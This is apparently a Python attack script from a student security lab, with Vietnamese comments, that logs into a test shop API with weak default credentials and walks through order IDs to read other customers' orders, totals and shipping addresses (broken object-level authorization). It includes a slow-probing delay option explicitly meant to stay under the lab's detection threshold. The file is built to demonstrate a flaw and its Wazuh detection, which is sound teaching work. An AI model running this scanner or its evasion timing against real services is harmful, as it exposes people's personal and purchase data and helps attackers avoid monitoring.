#!/usr/bin/env python3
"""KB2 — BOLA (Broken Object Level Authorization) Scanner (chạy trên Kali).

Đăng nhập bằng tài khoản customer yếu (mặc định: trang:123456), rồi duyệt qua
dải order ID (1..N) bằng GET /api/orders/{id}. Với OBJECT_AUTHZ=off (Before), API
trả về đơn hàng của NGƯỜI KHÁC → BOLA thành công.

Ngoài ra, script cũng quét endpoint /api/orders/{id}/invoice — endpoint này CỐ Ý
không kiểm quyền sở hữu ở CẢ HAI trạng thái cờ (mô phỏng developer quên).

Before (BEHAVIOR_MODULE=off): API trả 200, không ghi bola_suspect → Wazuh không biết.
After  (BEHAVIOR_MODULE=on):  behavior.py đếm foreign access, vượt ngưỡng → ghi
                               bola_suspect → Wazuh rule cảnh báo.

    python3 kb2_bola.py --target https://192.168.50.30 --insecure
    python3 kb2_bola.py --target https://192.168.50.30 --insecure --user vy --pass qwerty --range 1-50

Server DPOP=on: thêm --dpop (kẻ tấn công là user hợp lệ, tự sinh khóa và ký proof cho phiên của chính mình).
DPoP không phải control của KB2: token gắn khóa vẫn là token của kẻ tấn công; chặn được là nhờ OBJECT_AUTHZ.
Tự demo cách lách tầng phát hiện (điểm 6 tuần 4): dò chậm dưới ngưỡng 5 ID lạ / 300 s, ví dụ --delay 80
(cùng với --no-invoice để mỗi ID chỉ một request).
"""

import argparse
import json
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RESET = "\033[0m"


def load_dpop_key():
    """--dpop: kẻ tấn công TỰ SINH một khóa DPoP (EC P-256) và ký proof bằng khóa đó (common/dpop.py ở gốc repo).

    DPoP gắn token với khóa của client, không ngăn ai tự tạo khóa cho phiên của chính mình — nên nó không phải
    control của kịch bản này. Cần PyJWT + cryptography (pip install pyjwt cryptography)."""
    repo_root = Path(__file__).resolve().parent.parent
    if str(repo_root) not in sys.path:
        sys.path.insert(0, str(repo_root))
    try:
        from common.dpop import DPoPKey
    except ImportError as exc:
        print(f"{RED}--dpop cần PyJWT + cryptography (common/dpop.py): pip install pyjwt cryptography ({exc}){RESET}")
        sys.exit(1)
    return DPoPKey.generate()


def auth_headers(key, method: str, url: str, token: str | None = None) -> dict[str, str]:
    """Header xác thực: Bearer khi không có khóa; có khóa thì scheme DPoP + proof (kèm ath nếu có token)."""
    headers = {}
    if token is not None:
        headers["Authorization"] = f"{'DPoP' if key is not None else 'Bearer'} {token}"
    if key is not None:
        headers["DPoP"] = key.make_proof(method, url, access_token=token)
    return headers


def login(target: str, username: str, password: str, ctx: ssl.SSLContext | None, key=None) -> tuple[str, str]:
    """Đăng nhập, trả (access_token, refresh_cookie)."""
    body = json.dumps({"username": username, "password": password}).encode()
    req = urllib.request.Request(
        f"{target}/auth/login",
        data=body,
        headers={"Content-Type": "application/json", **auth_headers(key, "POST", f"{target}/auth/login")},
    )
    # Dùng CookieJar để bắt Set-Cookie: refresh_token (HttpOnly)
    cj = CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx),
    )
    with opener.open(req, timeout=10) as resp:
        data = json.loads(resp.read())

    access_token = data["access_token"]
    refresh_cookie = None
    for cookie in cj:
        if cookie.name == "refresh_token":
            refresh_cookie = cookie.value
            break

    return access_token, refresh_cookie


def scan_orders(
    target: str,
    access_token: str,
    id_start: int,
    id_end: int,
    delay: float,
    ctx: ssl.SSLContext | None,
    scan_invoice: bool,
    key=None,
    relogin=None,
) -> None:
    """Quét dải order ID, in kết quả.

    relogin: hàm không tham số trả access token mới. Dò chậm (--delay lớn) kéo dài hơn ACCESS_TOKEN_TTL_S nên token
    hết hạn giữa chừng; gặp 401 thì đăng nhập lại một lần rồi thử lại đúng ID đó.
    """
    state = {"token": access_token}

    def fetch(url: str):
        """GET có xác thực; 401 → đăng nhập lại (nếu có relogin) và thử lại một lần."""
        for attempt in (1, 2):
            req = urllib.request.Request(url, headers=auth_headers(key, "GET", url, state["token"]))
            try:
                return urllib.request.urlopen(req, context=ctx, timeout=10)
            except urllib.error.HTTPError as exc:
                if exc.code != 401 or relogin is None or attempt == 2:
                    raise
                print(f"  {YELLOW}401 — access token hết hạn, đăng nhập lại...{RESET}")
                state["token"] = relogin()

    total = id_end - id_start + 1
    found = 0
    foreign = 0
    not_found = 0

    print(f"\n{CYAN}[*] Quét GET /api/orders/{{id}} — ID {id_start}..{id_end} ({total} ID){RESET}")
    print(f"{'─' * 60}")

    for oid in range(id_start, id_end + 1):
        # GET /api/orders/{id}
        try:
            with fetch(f"{target}/api/orders/{oid}") as resp:
                order = json.loads(resp.read())
                found += 1
                # Nếu user_id khác mình → BOLA thành công
                owner = order.get("user_id", "?")
                status_ = order.get("status", "?")
                total_price = order.get("total", "?")
                print(f"  {GREEN}[ID {oid}] 200 OK — owner=user#{owner}, status={status_}, total={total_price}{RESET}")
        except urllib.error.HTTPError as exc:
            if exc.code == 404:
                not_found += 1
                if oid <= id_start + 5 or oid == id_end:
                    print(f"  {YELLOW}[ID {oid}] 404 (không tồn tại hoặc bị chặn){RESET}")
            else:
                print(f"  {RED}[ID {oid}] {exc.code}{RESET}")
        except OSError as exc:
            print(f"  {RED}[ID {oid}] LỖI: {exc}{RESET}")

        if delay > 0:
            time.sleep(delay)

    print(f"\n  Tìm thấy: {found}, Không tìm thấy/bị chặn: {not_found}")

    if not scan_invoice:
        return

    # Quét thêm /api/orders/{id}/invoice
    print(f"\n{CYAN}[*] Quét GET /api/orders/{{id}}/invoice — ID {id_start}..{id_end}{RESET}")
    print(f"{'─' * 60}")

    invoice_found = 0
    for oid in range(id_start, id_end + 1):
        try:
            with fetch(f"{target}/api/orders/{oid}/invoice") as resp:
                inv = json.loads(resp.read())
                invoice_found += 1
                addr = inv.get("shipping_address", "?")
                total_price = inv.get("total", "?")
                print(f"  {GREEN}[ID {oid}] 200 INVOICE — total={total_price}, address={addr}{RESET}")
        except urllib.error.HTTPError as exc:
            if exc.code == 404:
                if oid <= id_start + 3 or oid == id_end:
                    print(f"  {YELLOW}[ID {oid}] 404{RESET}")
            else:
                print(f"  {RED}[ID {oid}] {exc.code}{RESET}")
        except OSError as exc:
            print(f"  {RED}[ID {oid}] LỖI: {exc}{RESET}")

        if delay > 0:
            time.sleep(delay)

    print(f"\n  Invoice lấy được: {invoice_found}")


def attack(target: str, username: str, password: str, id_range: str,
           delay: float, insecure: bool, scan_invoice: bool, dpop: bool = False) -> None:
    ctx = ssl._create_unverified_context() if insecure else None
    key = load_dpop_key() if dpop else None

    print(f"{CYAN}[*] KB2 BOLA Scanner{RESET}")
    print(f"    Target : {target}")
    print(f"    User   : {username}")
    print(f"    Range  : {id_range}")
    print(f"    Invoice: {'có' if scan_invoice else 'không'}")

    # Bước 1: Đăng nhập
    print(f"\n{CYAN}[1] Đăng nhập...{RESET}")
    try:
        access_token, refresh_cookie = login(target, username, password, ctx, key)
    except (urllib.error.HTTPError, OSError) as exc:
        print(f"  {RED}Đăng nhập thất bại: {exc}{RESET}")
        sys.exit(1)

    print(f"  {GREEN}Đăng nhập thành công! Token: {access_token[:25]}…{RESET}")
    if refresh_cookie:
        print(f"  {GREEN}Refresh cookie: {refresh_cookie[:25]}…{RESET}")

    # Bước 2: Parse range
    parts = id_range.split("-")
    id_start = int(parts[0])
    id_end = int(parts[1]) if len(parts) > 1 else id_start

    # Bước 3: Quét
    start = time.time()
    scan_orders(target, access_token, id_start, id_end, delay, ctx, scan_invoice, key,
                relogin=lambda: login(target, username, password, ctx, key)[0])
    elapsed = time.time() - start

    print(f"\n{'─' * 60}")
    print(f"{CYAN}[*] Hoàn tất trong {elapsed:.1f}s{RESET}")
    print(f"  → Kiểm tra Wazuh: log_type=behavior, event_type=bola_suspect")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB2 BOLA scanner (lab đồ án).")
    parser.add_argument("--target", default="https://192.168.50.30", help="URL gốc")
    parser.add_argument("--user", default="trang", help="username đăng nhập (mặc định: trang)")
    parser.add_argument("--pass", dest="password", default="123456", help="password (mặc định: 123456)")
    parser.add_argument("--range", dest="id_range", default="1-20", help="dải order ID (mặc định: 1-20)")
    parser.add_argument("--delay", type=float, default=0.1, help="delay giữa request (giây)")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua cert tự ký")
    parser.add_argument("--no-invoice", action="store_true", help="không quét invoice")
    parser.add_argument("--dpop", action="store_true", help="server DPOP=on: tự sinh khóa và ký proof")
    args = parser.parse_args(argv)

    target = args.target.rstrip("/")
    attack(target, args.user, args.password, args.id_range, args.delay, args.insecure, not args.no_invoice, args.dpop)
    return 0


if __name__ == "__main__":
    sys.exit(main())
